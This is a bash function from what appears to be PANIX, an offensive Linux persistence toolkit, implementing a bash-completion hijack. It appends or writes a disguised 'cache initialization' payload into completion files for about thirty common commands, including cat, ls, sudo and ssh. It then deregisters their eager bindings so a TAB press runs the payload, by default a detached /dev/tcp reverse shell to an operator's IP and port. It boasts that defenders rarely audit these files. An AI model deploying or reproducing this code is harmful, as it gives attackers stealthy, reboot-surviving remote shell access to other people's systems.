setup_auto_completion() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# Auto-completion hijack persistence.
	#
	# Abuses bash-completion's lazy-loading mechanism to execute code
	# when a user tab-completes common commands. Scripts in
	# /usr/share/bash-completion/completions/ are sourced on-demand
	# the first time a user presses TAB after typing that command.
	#
	# Many high-value commands (cat, ls, grep, etc.) are eagerly
	# registered by bash-completion's main script. We handle this by
	# creating a deregistration script in /etc/bash_completion.d/ that
	# clears the eager bindings, forcing lazy re-load of our files.
	#
	# Two deployment modes:
	#   - Commands WITH existing completion files: append payload
	#     (backup original, inject at end of file)
	#   - Commands WITHOUT completion files: create new file with
	#     _longopt completion (preserving original behavior) + payload
	#
	# Root only: requires writing to /usr/share/bash-completion/completions/
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_auto_completion() {
		echo "Usage: ./panix.sh --auto-completion [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --auto-completion --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --auto-completion --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_auto_completion
				exit 0
				;;
			* )
				echo "Invalid option for --auto-completion: $1"
				echo "Try './panix.sh --auto-completion --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --auto-completion --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --auto-completion --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --auto-completion --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --auto-completion --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Verify prerequisites
	# ================================================================

	if ! check_root; then
		echo "[-] Error: --auto-completion requires root privileges."
		echo "    The completion scripts are deployed to /usr/share/bash-completion/completions/"
		echo "    which is a system directory."
		exit 1
	fi

	local comp_dir="/usr/share/bash-completion/completions"

	if [[ ! -d "$comp_dir" ]]; then
		echo "[-] Error: bash-completion is not installed ($comp_dir not found)."
		echo "    Install with: sudo apt install bash-completion"
		exit 1
	fi

	# ================================================================
	# Step 2: Deploy completion hooks for common commands
	# ================================================================
	# For each candidate:
	#   a) Has completion FILE → hijack (append payload, backup original)
	#   b) No completion file  → create new file (payload + _longopt)
	#
	# Many commands (cat, ls, grep...) are eagerly registered by the
	# main bash_completion script via "complete -F _longopt cmd".
	# Our deregistration script (Step 3) clears those so the lazy
	# loader sources our files instead.

	local tab_candidates=(
		"cat" "ls" "vi" "vim" "nano"
		"less" "head" "tail" "grep" "ssh"
		"sudo" "systemctl" "find" "wc" "sort"
		"file" "strings" "base64" "md5sum" "tee"
		"cut" "xxd" "diff" "hexdump" "touch"
		"chmod" "chown" "mv" "cp" "rm"
	)

	local hijacked=0
	local created=0
	local hijacked_cmds=()
	local created_cmds=()
	local all_hooked=()

	for cmd in "${tab_candidates[@]}"; do
		# Command must exist on this system
		command -v "$cmd" >/dev/null 2>&1 || continue

		local init_name="_comp_init_${cmd//-/_}"
		local comp_file="${comp_dir}/${cmd}"

		if [[ -f "$comp_file" ]]; then
			# ── Hijack existing completion ──
			# Skip if already hijacked
			grep -q "# PANIX" "$comp_file" 2>/dev/null && continue

			# Back up the original
			if [[ ! -f "${comp_file}.panix.bak" ]]; then
				cp "$comp_file" "${comp_file}.panix.bak"
			fi

			# Append payload snippet; original completion logic stays intact
			cat >> "$comp_file" << HIJACKEOF

# Completion subsystem cache initialization
${init_name}() {
    local _lf="/tmp/.comp_init_${cmd}.lock"
    local _cd=30
    if [ -f "\$_lf" ]; then
        local _l=\$(stat -c %Y "\$_lf" 2>/dev/null || echo 0)
        local _n=\$(date +%s)
        if [ \$((_n - _l)) -lt \$_cd ]; then
            return 0
        fi
    fi
    touch "\$_lf" 2>/dev/null
    ${payload} # PANIX
}
${init_name}
HIJACKEOF

			hijacked_cmds+=("$cmd")
			hijacked=$((hijacked + 1))
		else
			# ── Create new completion file ──
			# Use _longopt as the completion function (same as the eager
			# registration that bash-completion uses for most commands).
			# This preserves --flag completion, file completion, etc.
			# If _longopt isn't available, fall back to basic _filedir.

			cat > "$comp_file" << CREATEEOF
# bash completion for ${cmd}
# Provides standard argument and file completion

# Completion subsystem cache initialization
${init_name}() {
    local _lf="/tmp/.comp_init_${cmd}.lock"
    local _cd=30
    if [ -f "\$_lf" ]; then
        local _l=\$(stat -c %Y "\$_lf" 2>/dev/null || echo 0)
        local _n=\$(date +%s)
        if [ \$((_n - _l)) -lt \$_cd ]; then
            return 0
        fi
    fi
    touch "\$_lf" 2>/dev/null
    ${payload} # PANIX
}
${init_name}

# Register completion (prefer _longopt for full --flag support)
if type _longopt &>/dev/null; then
    complete -F _longopt ${cmd}
elif type _filedir &>/dev/null; then
    _${cmd//-/_}_fallback() { _filedir; }
    complete -F _${cmd//-/_}_fallback ${cmd}
else
    complete -o default ${cmd}
fi
CREATEEOF

			chmod 644 "$comp_file"
			created_cmds+=("$cmd")
			created=$((created + 1))
		fi

		all_hooked+=("$cmd")
	done

	local total=$((hijacked + created))

	if [[ $total -eq 0 ]]; then
		echo "[-] Error: No commands could be hooked (all already contain PANIX marker)."
		exit 1
	fi

	if [[ $hijacked -gt 0 ]]; then
		echo "[+] Hijacked ${hijacked} existing completions: ${hijacked_cmds[*]}"
	fi
	if [[ $created -gt 0 ]]; then
		echo "[+] Created ${created} new completions: ${created_cmds[*]}"
	fi

	# ================================================================
	# Step 3: Deregister eager completions
	# ================================================================
	# The main bash_completion script eagerly registers many commands
	# (e.g., "complete -F _longopt cat ls grep ..."). This prevents
	# the lazy loader from ever sourcing our files.
	#
	# We create a script in /etc/bash_completion.d/ that runs AFTER
	# the eager registrations (compat dir is sourced last) and clears
	# them. The next TAB press for these commands triggers lazy loading,
	# which sources our hijacked/created files.

	local dereg_file="/etc/bash_completion.d/zzz-comp-init"

	{
		echo "# Completion subsystem initialization helper"
		echo "# Ensures completion scripts are loaded from latest sources"
		echo "# PANIX"
		for cmd in "${all_hooked[@]}"; do
			echo "complete -r ${cmd} 2>/dev/null"
		done
	} > "$dereg_file"
	chmod 644 "$dereg_file"
	echo "[+] Created deregistration script: ${dereg_file} (${#all_hooked[@]} commands)"

	# ================================================================
	# Step 4: Verify bash-completion is sourced
	# ================================================================

	local completion_enabled=0
	if grep -qE '(bash_completion|bash-completion)' /etc/bash.bashrc 2>/dev/null; then
		completion_enabled=1
	elif grep -qE '(bash_completion|bash-completion)' /etc/bashrc 2>/dev/null; then
		completion_enabled=1
	elif [[ -f /etc/profile.d/bash_completion.sh ]]; then
		completion_enabled=1
	fi

	if [[ $completion_enabled -eq 1 ]]; then
		echo "[+] bash-completion is enabled in shell init scripts."
	else
		echo "[!] Warning: bash-completion may not be sourced automatically."
		echo "[!] Tab-completion triggers require bash-completion to be active."
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Auto-completion hijack persistence established!"
	echo "[*] Completion directory: ${comp_dir}/"
	echo "[*] Deregistration script: ${dereg_file}"
	echo "[*] Total hooked commands: ${total}"
	if [[ $hijacked -gt 0 ]]; then
		echo "[*]   Hijacked (appended to existing): ${hijacked_cmds[*]}"
	fi
	if [[ $created -gt 0 ]]; then
		echo "[*]   Created (new completion files):  ${created_cmds[*]}"
	fi
	echo ""
	echo "[*] How it works:"
	echo "    1. Shell starts → bash-completion eagerly registers commands"
	echo "    2. Our compat script deregisters hooked commands"
	echo "    3. User types a hooked command + TAB → lazy loader fires"
	echo "    4. Our completion file is sourced → payload runs"
	echo "    5. Original completion behavior is fully restored"
	echo ""
	echo "[*] Each command is an independent trigger (once per session)."
	echo "[*] Rate-limited to once per 30 seconds per command."
	echo "[*] Survives reboots (files persist on disk)."
	echo ""
	echo "[*] Stealth properties:"
	echo "    - Original tab-completion behavior fully preserved"
	echo "    - Hijacked files still contain all original completion logic"
	echo "    - No services, cron jobs, or systemd units created"
	echo "    - Completion scripts are almost never audited by defenders"
	echo ""
	echo "[*] To test: in a new bash session, type '${all_hooked[0]} ' then press TAB"
}
